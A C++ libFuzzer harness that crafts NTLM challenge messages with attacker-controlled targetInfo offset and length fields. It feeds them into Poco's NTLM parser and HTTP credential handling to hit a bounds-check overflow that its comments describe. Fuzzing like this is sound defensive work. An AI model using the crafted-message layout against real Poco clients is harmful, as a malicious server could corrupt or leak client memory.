#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

#include "Poco/MemoryStream.h"
#include "Poco/Net/HTTPCredentials.h"
#include "Poco/Net/HTTPRequest.h"
#include "Poco/Net/HTTPResponse.h"
#include "Poco/Net/NTLMCredentials.h"
#include "Poco/NullStream.h"

using namespace Poco;

// NTLM flag constants (mirroring the enum values used by NTLMCredentials;
// we only build a byte buffer, we do not re-implement the parser).
static const Poco::UInt32 FLAG_NEGOTIATE_UNICODE = 0x00000001;
static const Poco::UInt32 FLAG_NEGOTIATE_TARGET  = 0x00000004;
static const Poco::UInt32 FLAG_NEGOTIATE_NTLM    = 0x00000200;

static void put16(std::vector<unsigned char>& b, Poco::UInt16 v) {
	b.push_back((unsigned char)(v & 0xff));
	b.push_back((unsigned char)((v >> 8) & 0xff));
}
static void put32(std::vector<unsigned char>& b, Poco::UInt32 v) {
	b.push_back((unsigned char)(v & 0xff));
	b.push_back((unsigned char)((v >> 8) & 0xff));
	b.push_back((unsigned char)((v >> 16) & 0xff));
	b.push_back((unsigned char)((v >> 24) & 0xff));
}

extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {
	// We need at least: targetInfo length(2), targetInfo maxLen(2),
	// targetInfo offset(4), flags-extra byte(1), and a small payload tail.
	if (size < 9) return 0;

	// Carve the attacker-controlled targetInfo descriptor fields.
	// Give libFuzzer the FULL range of these — do not clamp to "safe" values.
	Poco::UInt16 tiLen    = (Poco::UInt16)(data[0] | (data[1] << 8));
	Poco::UInt16 tiMaxLen = (Poco::UInt16)(data[2] | (data[3] << 8));
	Poco::UInt32 tiOffset = (Poco::UInt32)(data[4] | (data[5] << 8) |
	                                       (data[6] << 16) | (data[7] << 24));

	// The remaining bytes become the physical message tail (so the
	// base64-decoded buffer has some real backing data whose size the
	// fuzzer also varies, but which the crafted offset/length overrun).
	const uint8_t *payload = data + 8;
	size_t payloadLen = size - 8;

	// --- Build the NTLM type-2 (challenge) message in-harness ---
	// Layout the parser reads (little-endian via BinaryReader):
	//   [0..6]   "NTLMSSP"
	//   [7]      0x00
	//   [8..11]  type == 2 (CHALLENGE)
	//   [12..19] targetDesc (len u16, maxLen u16, offset u32)  <-- kept in-bounds
	//   [20..23] flags u32  (NEGOTIATE_TARGET|NEGOTIATE_UNICODE)
	//   [24..31] challenge (8 bytes)
	//   [32..39] reserved (8 bytes, only read when NEGOTIATE_TARGET)
	//   [40..47] targetInfoDesc (len u16, maxLen u16, offset u32) <-- fuzzer owns
	//   [48..]   trailing payload
	std::vector<unsigned char> msg;
	msg.reserve(64 + payloadLen);

	static const char kSig[8] = {'N','T','L','M','S','S','P','\0'};
	msg.insert(msg.end(), kSig, kSig + 8);          // "NTLMSSP\0"

	put32(msg, 2);                                  // type == CHALLENGE

	// targetDesc: keep it VALID & in-bounds so the targetDesc check passes
	// and execution reaches the targetInfo branch we actually want.
	// offset will point just past the fixed header region we lay down.
	const Poco::UInt16 targetLen = 0;               // 0 => target branch skipped
	const Poco::UInt32 targetOff = 48;              // in-bounds pointer
	put16(msg, targetLen);                          // targetDesc.length
	put16(msg, targetLen);                          // targetDesc.maxLength
	put32(msg, targetOff);                          // targetDesc.offset

	// flags: force the NEGOTIATE_TARGET + UNICODE path, plus NTLM so the
	// outer createNTLMMessage doesn't bail early on the NTLM feature check.
	Poco::UInt32 flags = FLAG_NEGOTIATE_UNICODE | FLAG_NEGOTIATE_TARGET |
	                     FLAG_NEGOTIATE_NTLM;
	// let one fuzz byte perturb the low flag bits too (keep the two we need)
	flags |= (Poco::UInt32)data[8];
	flags |= FLAG_NEGOTIATE_UNICODE | FLAG_NEGOTIATE_TARGET;
	put32(msg, flags);                              // flags

	for (int i = 0; i < 8; ++i) msg.push_back(0);   // challenge (8 bytes)
	for (int i = 0; i < 8; ++i) msg.push_back(0);   // reserved  (8 bytes)

	// targetInfo descriptor — THE controlled fields. Offset/length are
	// left entirely to the fuzzer; the parser only checks
	// (offset + length > size), which overflows / is bypassable, and then
	// performs targetInfo.assign(buffer+offset, buffer+offset+length).
	put16(msg, tiLen);                              // targetInfoDesc.length
	put16(msg, tiMaxLen);                           // targetInfoDesc.maxLength
	put32(msg, tiOffset);                           // targetInfoDesc.offset

	// trailing real bytes (bounds the true heap buffer)
	msg.insert(msg.end(), payload, payload + payloadLen);

	// --- Route A: direct parse (fast, deep, tight loop on the sibling site) ---
	try {
		Net::NTLMCredentials::ChallengeMessage challengeMsg;
		// Pass the real buffer and its real size; the crafted descriptor
		// fields are what violate the length assumption.
		Net::NTLMCredentials::parseChallengeMessage(&msg[0], msg.size(), challengeMsg);
	} catch (const std::exception &) {
	}

	// --- Route B: full HTTP path, matching the PoC's bytes->API mapping ---
	// Encode our crafted challenge and drive it through HTTPCredentials.
	try {
		std::string b64 = Net::NTLMCredentials::toBase64(msg);

		std::string raw;
		raw  = "HTTP/1.1 401 Unauthorized\r\n";
		raw += "WWW-Authenticate: NTLM " + b64 + "\r\n";
		raw += "Host: host\r\n";
		raw += "\r\n";

		MemoryInputStream stream(raw.data(), raw.size());
		Net::HTTPResponse response;
		response.read(stream);

		Net::HTTPRequest request(Net::HTTPRequest::HTTP_GET, "/");
		request.setHost("host");

		Net::HTTPCredentials creds;
		creds.setUsername("user@DOMAIN");
		creds.setPassword("pass");
		creds.authenticate(request, response);
	} catch (const std::exception &) {
	}

	return 0;
}